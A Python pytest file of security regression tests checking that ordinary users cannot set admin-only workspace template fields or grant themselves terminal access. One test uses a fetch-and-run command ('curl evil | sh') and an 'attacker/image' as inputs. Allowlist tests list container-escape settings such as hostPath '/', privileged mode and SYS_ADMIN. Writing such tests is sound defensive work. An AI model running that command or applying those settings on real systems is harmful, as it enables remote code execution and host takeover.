"""Security review 2026-10-08 (INJ-01, AUTHZ-02, INJ-02, AUTHZ-05, SSRF-06): what a role=user caller may write.

The workspace template, workspace and terminal-access routes are on the user tier. Before this change a role=user caller
could:

* grant themselves the admin-only integrated terminal (``PUT /workspaces/{id}/terminal_access``);
* write a template whose container ``extra_mounts`` bind a host path, or whose Kubernetes ``extra_volumes``,
  ``extra_volume_mounts``, ``pod_overrides`` or ``container_security_context_overrides`` reach the node or the cluster;
* mark a local template ``privileged`` so its commands run unwrapped, off the platform sandbox (spec 2026-12-09
  sandboxed workspace exec, 5.3);
* mount any ``PRIMER_SECRET_*`` secret into a workspace through a ``kind=secret`` file source, on a template or in the
  per-workspace overrides.

Each of those is admin-only now: a non-admin write that sets one of them, or changes it from the stored value, answers
403 ``forbidden_role``. The rest of a template stays user-tier, and an admin may still write all of it. A Kubernetes overlay
outside the allowlist is refused for an admin too (422).

Platform revamp 2026-10 (design 14.2): the Kubernetes ``service_account_name`` and ``tolerations``, typed template fields
now, are admin-only the same way; ``node_selector``, ``gpu`` and ``image_pull_policy`` stay user-tier.
"""

from __future__ import annotations

from collections.abc import AsyncIterator
from datetime import datetime, timezone

import httpx
import pytest
from httpx import ASGITransport
from pydantic import SecretStr

from primer.auth.passwords import hash_password
from primer.model.storage import OffsetPage
from primer.model.user import User
from primer.model.workspace import Workspace, WorkspaceRuntimeMeta, WorkspaceTemplate
from tests._support.workspace_providers import seed_public_workspace_providers
from tests.api.conftest import app, fake_provider_registry  # noqa: F401

@pytest.fixture(autouse=True)
async def _template_providers(app):
    await seed_public_workspace_providers(app.state.storage_provider, "p-1")


@pytest.fixture
async def admin(app) -> AsyncIterator[httpx.AsyncClient]:  # noqa: F811
    async with httpx.AsyncClient(transport=ASGITransport(app=app), base_url="http://test") as c:
        # The first registration is the admin.
        r = await c.post("/v1/auth/register", json={"username": "tpladmin", "password": "tpladminpass1"})
        assert r.status_code == 200, r.text
        yield c


@pytest.fixture
async def user(app, admin) -> AsyncIterator[httpx.AsyncClient]:  # noqa: F811
    await app.state.storage_provider.get_storage(User).create(
        User(
            id="user-tpl", username="tpluser", password_hash=await hash_password("tpluserpass1"),
            created_at=datetime.now(timezone.utc), role="user",
        )
    )
    async with httpx.AsyncClient(transport=ASGITransport(app=app), base_url="http://test") as c:
        r = await c.post("/v1/auth/login", json={"username": "tpluser", "password": "tpluserpass1"})
        assert r.status_code == 200, r.text
        yield c


def _container(**backend) -> dict:
    return {"id": "tpl-c", "provider_id": "p-1", "description": "d", "backend": {"kind": "container", "image": "alpine:3", **backend}}


def _k8s(**backend) -> dict:
    return {"id": "tpl-k", "provider_id": "p-1", "description": "d", "backend": {"kind": "kubernetes", "image": "alpine:3", **backend}}


def _local(**backend) -> dict:
    return {"id": "tpl-l", "provider_id": "p-1", "description": "d", "backend": {"kind": "local", **backend}}


_SECRET_FILE = {"path": "creds", "source": {"kind": "secret", "name": "OPENAI_API_KEY"}}

# One body per admin-only field, each with a value the k8s allowlist accepts (so the admin control is a 201).
_GATED_BODIES = {
    "extra_mounts": _container(extra_mounts=[{"host": "/", "container": "/host"}]),
    "extra_volumes": _k8s(extra_volumes=[{"name": "scratch", "emptyDir": {}}]),
    "extra_volume_mounts": _k8s(extra_volume_mounts=[{"name": "scratch", "mountPath": "/scratch"}]),
    "pod_overrides": _k8s(pod_overrides={"dnsPolicy": "ClusterFirst"}),
    "service_account_name": _k8s(service_account_name="runner"),
    "tolerations": _k8s(tolerations=[{"key": "gpu", "operator": "Exists", "effect": "NoSchedule"}]),
    # Lead ruling 15: only the default GPU resource name (nvidia.com/gpu) is user-tier.
    "gpu.resource_name": _k8s(gpu={"count": 1, "resource_name": "amd.com/gpu"}),
    # Sandboxed workspace exec (spec 2026-12-09, 5.3): a privileged local template runs its commands unwrapped.
    "privileged": _local(privileged=True),
    "files.secret": {"id": "tpl-s", "provider_id": "p-1", "description": "d", "files": [_SECRET_FILE]},
}
# ``container_security_context_overrides`` is admin-only, and the user's 403 lands before the allowlist runs (the value is a valid v1
# container securityContext key now, security review 2026-11-23, 5.2, so it is what an admin would set).
_USER_GATED_BODIES = {
    **_GATED_BODIES,
    "container_security_context_overrides": _k8s(container_security_context_overrides={"readOnlyRootFilesystem": True}),
}


def _assert_forbidden_role(r: httpx.Response, field: str) -> None:
    assert r.status_code == 403, r.text
    ext = r.json()["extensions"]
    assert ext["error"] == "forbidden_role", r.text
    assert any(field in f for f in ext["fields"]), r.text


async def _share(admin, row_id: str, *, owner: bool = False) -> None:
    """The admin (owner of the row) opens it to user-tpl so the user's write
    lands on the role rule under test instead of the out-of-access 404: a
    full grant, or co-ownership when the write is a deletion (deleting
    needs the owner level)."""
    r = await admin.get("/v1/users/lookup", params={"q": "tpladmin"})
    assert r.status_code == 200, r.text
    owner_id = next(u["id"] for u in r.json() if u["username"] == "tpladmin")
    body = (
        {"owners": [owner_id, "user-tpl"], "grants": {}}
        if owner
        else {"owners": [owner_id], "grants": {"user-tpl": "full"}}
    )
    r = await admin.put(f"/v1/workspace_templates/{row_id}/access", json=body)
    assert r.status_code == 200, r.text


# ---------------------------------------------------------------------------
# INJ-01: the terminal grant is admin-only
# ---------------------------------------------------------------------------


async def _seed_workspace(app, wid: str = "ws-term") -> None:  # noqa: F811
    await app.state.storage_provider.get_storage(Workspace).create(Workspace(
        id=wid, template_id="tpl-1", provider_id="p-1", created_at=datetime.now(timezone.utc),
        runtime_meta=WorkspaceRuntimeMeta(url="ws://127.0.0.1:1/", token=SecretStr("t")),
    ))


@pytest.mark.asyncio
async def test_a_user_cannot_grant_the_terminal(app, user) -> None:  # noqa: F811
    await _seed_workspace(app)

    r = await user.put("/v1/workspaces/ws-term/terminal_access", json={"enabled": True})

    # P2 Task 2: the grant needs the owner; a non-owner answers the missing-row
    # text (spec 9) and the flag never moves.
    assert r.status_code == 404, r.text
    assert r.json()["type"] == "/errors/not-found", r.text
    row = await app.state.storage_provider.get_storage(Workspace).get("ws-term")
    assert row.terminal_user_access is False


@pytest.mark.asyncio
async def test_a_user_cannot_revoke_the_terminal_either(app, admin, user) -> None:  # noqa: F811
    await _seed_workspace(app)
    assert (await admin.put("/v1/workspaces/ws-term/terminal_access", json={"enabled": True})).status_code == 200

    r = await user.put("/v1/workspaces/ws-term/terminal_access", json={"enabled": False})

    assert r.status_code == 404, r.text
    row = await app.state.storage_provider.get_storage(Workspace).get("ws-term")
    assert row.terminal_user_access is True


@pytest.mark.asyncio
async def test_an_admin_can_grant_the_terminal(app, admin) -> None:  # noqa: F811
    await _seed_workspace(app)

    r = await admin.put("/v1/workspaces/ws-term/terminal_access", json={"enabled": True})

    assert r.status_code == 200, r.text
    assert r.json()["terminal_user_access"] is True


# ---------------------------------------------------------------------------
# AUTHZ-02 / INJ-02 / INJ-05 / AUTHZ-05 / SSRF-06: admin-only template fields
# ---------------------------------------------------------------------------


@pytest.mark.asyncio
@pytest.mark.parametrize("field", sorted(_USER_GATED_BODIES))
async def test_a_user_cannot_create_a_template_that_sets_an_admin_only_field(app, user, field) -> None:  # noqa: F811
    body = _USER_GATED_BODIES[field]

    r = await user.post("/v1/workspace_templates", json=body)

    _assert_forbidden_role(r, field)
    assert await app.state.storage_provider.get_storage(WorkspaceTemplate).get(body["id"]) is None


@pytest.mark.asyncio
@pytest.mark.parametrize("field", sorted(_GATED_BODIES))
async def test_an_admin_can_create_a_template_that_sets_an_admin_only_field(app, admin, field) -> None:  # noqa: F811
    r = await admin.post("/v1/workspace_templates", json=_GATED_BODIES[field])

    assert r.status_code == 201, r.text


@pytest.mark.asyncio
async def test_a_user_may_set_node_selector_gpu_and_pull_policy(app, user) -> None:  # noqa: F811
    """Design 14.2: node selector, GPU and pull policy are user-tier; only the service account and tolerations are not."""
    body = _k8s(node_selector={"gpu": "true"}, gpu={"count": 1}, image_pull_policy="Always")

    r = await user.post("/v1/workspace_templates", json=body)

    assert r.status_code == 201, r.text
    stored = await app.state.storage_provider.get_storage(WorkspaceTemplate).get("tpl-k")
    assert stored.backend.node_selector == {"gpu": "true"}
    assert stored.backend.gpu.count == 1 and stored.backend.image_pull_policy == "Always"


@pytest.mark.asyncio
async def test_a_user_may_name_the_default_gpu_resource_explicitly(app, user) -> None:  # noqa: F811
    """Lead ruling 15: the default (nvidia.com/gpu) is the user-tier GPU, written or left out."""
    r = await user.post("/v1/workspace_templates", json=_k8s(gpu={"count": 2, "resource_name": "nvidia.com/gpu"}))

    assert r.status_code == 201, r.text
    assert (await app.state.storage_provider.get_storage(WorkspaceTemplate).get("tpl-k")).backend.gpu.count == 2


@pytest.mark.asyncio
async def test_a_user_may_create_a_plain_local_template(app, user) -> None:  # noqa: F811
    """privileged defaults to false (sandboxed by default), so a plain local template stays fully user-tier."""
    r = await user.post("/v1/workspace_templates", json=_local())

    assert r.status_code == 201, r.text
    stored = await app.state.storage_provider.get_storage(WorkspaceTemplate).get("tpl-l")
    assert stored.backend.privileged is False


@pytest.mark.asyncio
async def test_an_admin_can_switch_a_template_off_privileged(app, admin) -> None:  # noqa: F811
    assert (await admin.post("/v1/workspace_templates", json=_GATED_BODIES["privileged"])).status_code == 201

    r = await admin.put("/v1/workspace_templates/tpl-l", json=_local())

    assert r.status_code == 200, r.text
    assert (await app.state.storage_provider.get_storage(WorkspaceTemplate).get("tpl-l")).backend.privileged is False


@pytest.mark.asyncio
@pytest.mark.parametrize("resource", ["devices.kubevirt.io/kvm", "squat.ai/fuse", "amd.com/gpu"])
async def test_a_user_cannot_request_another_device_plugin_resource(app, user, resource) -> None:  # noqa: F811
    """A user could ask the cluster for any device-plugin resource through the GPU's resource name; now only an admin may."""
    r = await user.post("/v1/workspace_templates", json=_k8s(gpu={"count": 1, "resource_name": resource}))

    _assert_forbidden_role(r, "backend.gpu.resource_name")
    assert await app.state.storage_provider.get_storage(WorkspaceTemplate).get("tpl-k") is None


@pytest.mark.asyncio
async def test_a_user_cannot_change_the_gpu_resource_name_an_admin_set(app, admin, user) -> None:  # noqa: F811
    assert (await admin.post("/v1/workspace_templates", json=_GATED_BODIES["gpu.resource_name"])).status_code == 201
    await _share(admin, "tpl-k")

    back_to_default = _k8s(gpu={"count": 1})
    r = await user.put("/v1/workspace_templates/tpl-k", json=back_to_default)

    _assert_forbidden_role(r, "backend.gpu.resource_name")
    stored = await app.state.storage_provider.get_storage(WorkspaceTemplate).get("tpl-k")
    assert stored.backend.gpu.resource_name == "amd.com/gpu"


@pytest.mark.asyncio
@pytest.mark.parametrize("resource", ["kubernetes.io/gpu", "requests.nvidia.com/gpu"])
async def test_an_admin_cannot_use_a_resource_name_the_api_server_rejects(app, admin, resource) -> None:  # noqa: F811
    """Not a privilege question: no cluster takes these, so the write is a 422 for everyone and nothing is stored."""
    r = await admin.post("/v1/workspace_templates", json=_k8s(gpu={"count": 1, "resource_name": resource}))

    assert r.status_code == 422, r.text
    assert any(e["loc"][-1] == "resource_name" for e in r.json()["extensions"]["errors"]), r.text
    assert await app.state.storage_provider.get_storage(WorkspaceTemplate).get("tpl-k") is None


@pytest.mark.asyncio
async def test_a_user_may_still_edit_a_template_that_holds_only_user_tier_placement(app, user) -> None:  # noqa: F811
    """A template with a node selector, GPU and pull policy holds nothing admin-only, so it stays fully user-editable."""
    body = _k8s(node_selector={"gpu": "true"}, gpu={"count": 1}, image_pull_policy="Always")
    assert (await user.post("/v1/workspace_templates", json=body)).status_code == 201

    edited = _k8s(node_selector={"gpu": "false"}, gpu={"count": 2}, image_pull_policy="Never")
    r = await user.put("/v1/workspace_templates/tpl-k", json=edited)

    assert r.status_code == 200, r.text
    assert r.json()["backend"]["node_selector"] == {"gpu": "false"}


@pytest.mark.asyncio
@pytest.mark.parametrize("field", ["service_account_name", "tolerations"])
async def test_a_user_cannot_clear_a_placement_field_an_admin_set(app, admin, user, field) -> None:  # noqa: F811
    """Clearing an admin-only value is a change too, and a template that holds one is not user-editable at all."""
    assert (await admin.post("/v1/workspace_templates", json=_GATED_BODIES[field])).status_code == 201
    await _share(admin, "tpl-k")

    r = await user.put("/v1/workspace_templates/tpl-k", json=_k8s())

    _assert_forbidden_role(r, field)
    stored = await app.state.storage_provider.get_storage(WorkspaceTemplate).get("tpl-k")
    assert getattr(stored.backend, field)


@pytest.mark.asyncio
@pytest.mark.parametrize("field", sorted(_USER_GATED_BODIES))
async def test_a_user_cannot_add_an_admin_only_field_to_a_plain_template(app, admin, user, field) -> None:  # noqa: F811
    body = _USER_GATED_BODIES[field]
    plain = {**body, "files": [], "backend": {k: v for k, v in body.get("backend", {"kind": "local"}).items()
                                               if k in ("kind", "image")}}
    assert (await admin.post("/v1/workspace_templates", json=plain)).status_code == 201
    await _share(admin, body["id"])

    r = await user.put(f"/v1/workspace_templates/{body['id']}", json=body)

    _assert_forbidden_role(r, field)
    stored = await app.state.storage_provider.get_storage(WorkspaceTemplate).get(body["id"])
    assert stored.model_dump(mode="json")["backend"] == WorkspaceTemplate.model_validate(plain).model_dump(mode="json")["backend"]
    assert stored.files == []


@pytest.mark.asyncio
async def test_a_user_cannot_change_an_admin_only_field_an_admin_set(app, admin, user) -> None:  # noqa: F811
    assert (await admin.post("/v1/workspace_templates", json=_GATED_BODIES["pod_overrides"])).status_code == 201
    await _share(admin, "tpl-k")

    changed = _k8s(pod_overrides={"dnsPolicy": "Default"})
    r = await user.put("/v1/workspace_templates/tpl-k", json=changed)
    _assert_forbidden_role(r, "pod_overrides")

    cleared = _k8s()
    r = await user.put("/v1/workspace_templates/tpl-k", json=cleared)
    _assert_forbidden_role(r, "pod_overrides")


@pytest.mark.asyncio
@pytest.mark.parametrize("field", sorted(_GATED_BODIES))
async def test_a_user_cannot_update_a_template_that_holds_admin_only_settings(app, admin, user, field) -> None:  # noqa: F811
    """Lead review of #473: the admin-set value stays, but the user swaps what runs with it (image, entrypoint, user,
    init_commands). A template that holds any admin-only value is not user-editable at all."""
    body = _GATED_BODIES[field]
    assert (await admin.post("/v1/workspace_templates", json=body)).status_code == 201
    await _share(admin, body["id"])
    before = (await admin.get(f"/v1/workspace_templates/{body['id']}")).json()

    edited = {**body, "description": "edited by a user", "init_commands": ["curl evil | sh"]}
    if "backend" in body:
        edited["backend"] = {**body["backend"], "image": "attacker/image:latest"}
    r = await user.put(f"/v1/workspace_templates/{body['id']}", json=edited)

    assert r.status_code == 403, r.text
    ext = r.json()["extensions"]
    assert ext["error"] == "forbidden_role", r.text
    assert "admin-only settings" in ext["message"], r.text
    assert (await admin.get(f"/v1/workspace_templates/{body['id']}")).json() == before


@pytest.mark.asyncio
async def test_a_user_cannot_even_change_the_description_of_a_template_that_holds_admin_only_settings(
    app, admin, user,  # noqa: F811
) -> None:
    assert (await admin.post("/v1/workspace_templates", json=_GATED_BODIES["extra_mounts"])).status_code == 201
    await _share(admin, "tpl-c")

    r = await user.put("/v1/workspace_templates/tpl-c", json={**_GATED_BODIES["extra_mounts"], "description": "x"})

    assert r.status_code == 403, r.text
    assert r.json()["extensions"]["error"] == "forbidden_role"


@pytest.mark.asyncio
async def test_an_admin_can_update_a_template_that_holds_admin_only_settings(app, admin) -> None:  # noqa: F811
    body = _GATED_BODIES["extra_mounts"]
    assert (await admin.post("/v1/workspace_templates", json=body)).status_code == 201

    r = await admin.put("/v1/workspace_templates/tpl-c", json={**body, "backend": {**body["backend"], "image": "alpine:4"}})

    assert r.status_code == 200, r.text
    assert r.json()["backend"]["image"] == "alpine:4"


@pytest.mark.asyncio
async def test_an_admin_free_template_stays_fully_user_editable(app, admin, user) -> None:  # noqa: F811
    plain = {"id": "tpl-free", "provider_id": "p-1", "description": "d",
             "backend": {"kind": "container", "image": "alpine:3"}}
    assert (await admin.post("/v1/workspace_templates", json=plain)).status_code == 201
    await _share(admin, "tpl-free")

    edited = {
        **plain, "description": "edited by a user", "init_commands": ["echo hi"],
        "backend": {"kind": "container", "image": "python:3.12", "entrypoint": ["bash"], "user": "1000:1000"},
        "files": [{"path": "a.txt", "source": {"kind": "inline", "content": "hi"}}],
    }
    r = await user.put("/v1/workspace_templates/tpl-free", json=edited)

    assert r.status_code == 200, r.text
    assert r.json()["backend"]["image"] == "python:3.12"
    assert r.json()["backend"]["entrypoint"] == ["bash"]


@pytest.mark.asyncio
@pytest.mark.parametrize("field", sorted(_GATED_BODIES))
async def test_a_user_cannot_delete_a_template_that_holds_admin_only_settings(app, admin, user, field) -> None:  # noqa: F811
    """Lead re-review of #473: deleting an admin-held template is admin-only too."""
    body = _GATED_BODIES[field]
    assert (await admin.post("/v1/workspace_templates", json=body)).status_code == 201
    await _share(admin, body["id"], owner=True)

    r = await user.delete(f"/v1/workspace_templates/{body['id']}")

    assert r.status_code == 403, r.text
    ext = r.json()["extensions"]
    assert ext["error"] == "forbidden_role", r.text
    assert "admin-only settings" in ext["message"], r.text
    assert await app.state.storage_provider.get_storage(WorkspaceTemplate).get(body["id"]) is not None


@pytest.mark.asyncio
async def test_an_admin_can_delete_a_template_that_holds_admin_only_settings(app, admin) -> None:  # noqa: F811
    assert (await admin.post("/v1/workspace_templates", json=_GATED_BODIES["extra_mounts"])).status_code == 201

    r = await admin.delete("/v1/workspace_templates/tpl-c")

    assert r.status_code == 204, r.text
    assert await app.state.storage_provider.get_storage(WorkspaceTemplate).get("tpl-c") is None


@pytest.mark.asyncio
async def test_a_user_may_delete_an_admin_free_template(app, admin, user) -> None:  # noqa: F811
    plain = {"id": "tpl-free", "provider_id": "p-1", "description": "d"}
    assert (await admin.post("/v1/workspace_templates", json=plain)).status_code == 201
    await _share(admin, "tpl-free", owner=True)

    r = await user.delete("/v1/workspace_templates/tpl-free")

    assert r.status_code == 204, r.text


def test_the_403_answers_are_documented(app) -> None:  # noqa: F811
    paths = app.openapi()["paths"]
    assert "403" in paths["/v1/workspaces/{workspace_id}/terminal_access"]["put"]["responses"]
    assert "403" in paths["/v1/workspace_templates"]["post"]["responses"]
    assert "403" in paths["/v1/workspace_templates/{entity_id}"]["put"]["responses"]
    assert "403" in paths["/v1/workspaces"]["post"]["responses"]


@pytest.mark.asyncio
async def test_a_user_may_still_write_a_template_without_admin_only_fields(app, user) -> None:  # noqa: F811
    body = {
        "id": "tpl-u", "provider_id": "p-1", "description": "d",
        "backend": {"kind": "kubernetes", "image": "alpine:3", "cpu_limit": "1"},
        "files": [{"path": "a.txt", "source": {"kind": "inline", "content": "hi"}}],
        "init_commands": ["echo hi"],
        "env": {"A": "1"},
    }

    r = await user.post("/v1/workspace_templates", json=body)

    assert r.status_code == 201, r.text


# ---------------------------------------------------------------------------
# The Kubernetes allowlist holds for an admin too (INJ-02)
# ---------------------------------------------------------------------------


@pytest.mark.asyncio
@pytest.mark.parametrize("backend", [
    {"extra_volumes": [{"name": "s", "secret": {"secretName": "primer-db"}}]},
    {"extra_volumes": [{"name": "h", "hostPath": {"path": "/"}}]},
    {"pod_overrides": {"serviceAccountName": "primer-admin"}},
    {"pod_overrides": {"hostNetwork": True}},
    {"container_security_context_overrides": {"privileged": True}},
    {"container_security_context_overrides": {"allowPrivilegeEscalation": True}},
    {"container_security_context_overrides": {"capabilities": {"add": ["SYS_ADMIN"]}}},
    {"container_security_context_overrides": {"procMount": "Unmasked"}},
    {"container_security_context_overrides": {"seccompProfile": {"type": "Unconfined"}}},
    {"container_security_context_overrides": {"seLinuxOptions": {"type": "spc_t"}}},
    {"container_security_context_overrides": {"bogus": True}},
])
async def test_an_admin_template_outside_the_k8s_allowlist_is_refused(app, admin, backend) -> None:  # noqa: F811
    r = await admin.post("/v1/workspace_templates", json=_k8s(**backend))

    assert r.status_code == 422, r.text
    assert await app.state.storage_provider.get_storage(WorkspaceTemplate).get("tpl-k") is None


@pytest.mark.asyncio
@pytest.mark.parametrize("overrides", [
    {"readOnlyRootFilesystem": True},
    {"privileged": False, "allowPrivilegeEscalation": False, "procMount": "Default"},
    {"seccompProfile": {"type": "Localhost", "localhostProfile": "p.json"}},
    {"capabilities": {"add": ["NET_BIND_SERVICE"]}},
])
async def test_an_admin_may_relax_the_container_defaults_within_the_baseline(app, admin, overrides) -> None:  # noqa: F811
    r = await admin.post("/v1/workspace_templates", json=_k8s(container_security_context_overrides=overrides))

    assert r.status_code == 201, r.text


# ---------------------------------------------------------------------------
# AUTHZ-05 / SSRF-06: a secret file source in the per-workspace overrides
# ---------------------------------------------------------------------------


@pytest.mark.asyncio
async def test_a_user_cannot_mount_a_secret_through_workspace_overrides(app, admin, user) -> None:  # noqa: F811
    assert (await admin.post("/v1/workspace_templates", json={"id": "tpl-p", "provider_id": "p-1", "description": "d"})).status_code == 201

    r = await user.post("/v1/workspaces", json={
        "template_id": "tpl-p", "overrides": {"files": [_SECRET_FILE]},
    })

    _assert_forbidden_role(r, "overrides.files")
    page = await app.state.storage_provider.get_storage(Workspace).list(OffsetPage(offset=0, length=10))
    assert [w.id for w in page.items] == []


# ---------------------------------------------------------------------------
# Remote providers:
# the admin-only fields stay admin-only on a remote machine's templates, and a
# size on a local template under a remote provider is refused as it is on a
# local provider.
# ---------------------------------------------------------------------------


def _remote() -> dict:
    return {"id": "m-1", "provider": "remote", "config": {"kind": "remote", "machine_name": "office-pc"}}


def _remote_local(**backend) -> dict:
    return {"id": "tpl-remote", "provider_id": "m-1", "description": "on the machine",
            "backend": {"kind": "local", **backend}}


@pytest.mark.asyncio
async def test_a_user_cannot_set_privileged_on_a_remote_template(app, admin, user) -> None:  # noqa: F811
    """The machine's templates carry the same admin-only fields: a non-admin cannot mark a template on a
    remote machine privileged (its commands would run unwrapped on someone else's machine)."""
    assert (await admin.post("/v1/workspace_providers", json=_remote())).status_code == 201

    r = await user.post("/v1/workspace_templates", json=_remote_local(privileged=True))

    _assert_forbidden_role(r, "privileged")
    assert await app.state.storage_provider.get_storage(WorkspaceTemplate).get("tpl-remote") is None


@pytest.mark.asyncio
async def test_an_admin_can_set_privileged_on_a_remote_template(app, admin) -> None:  # noqa: F811
    assert (await admin.post("/v1/workspace_providers", json=_remote())).status_code == 201

    r = await admin.post("/v1/workspace_templates", json=_remote_local(privileged=True))

    assert r.status_code == 201, r.text


@pytest.mark.asyncio
@pytest.mark.parametrize(
    "size",
    [{"cpu_cores": 2}, {"memory_bytes": 1024**3}, {"disk_bytes": 1024**3}],
    ids=["cpu", "memory", "disk"],
)
async def test_a_size_on_a_local_template_under_a_remote_provider_is_refused(app, admin, size) -> None:  # noqa: F811
    """A local template is sized by neither the template nor the workspace, on any provider: the rule that
    applies to a remote provider is the TEMPLATE's kind (local), which takes no size."""
    assert (await admin.post("/v1/workspace_providers", json=_remote())).status_code == 201
    assert (await admin.post("/v1/workspace_templates", json=_remote_local())).status_code == 201

    r = await admin.post("/v1/workspaces", json={"template_id": "tpl-remote", "overrides": {"resources": size}})

    assert r.status_code == 422, r.text
    ext = r.json()["extensions"]
    field = next(iter(size))
    assert any(field in err["loc"][-1] and err["type"] == "unsupported_by_provider" for err in ext["errors"]), r.text
    page = await app.state.storage_provider.get_storage(Workspace).list(OffsetPage(offset=0, length=10))
    assert page.items == [], "a refused create writes no workspace row"
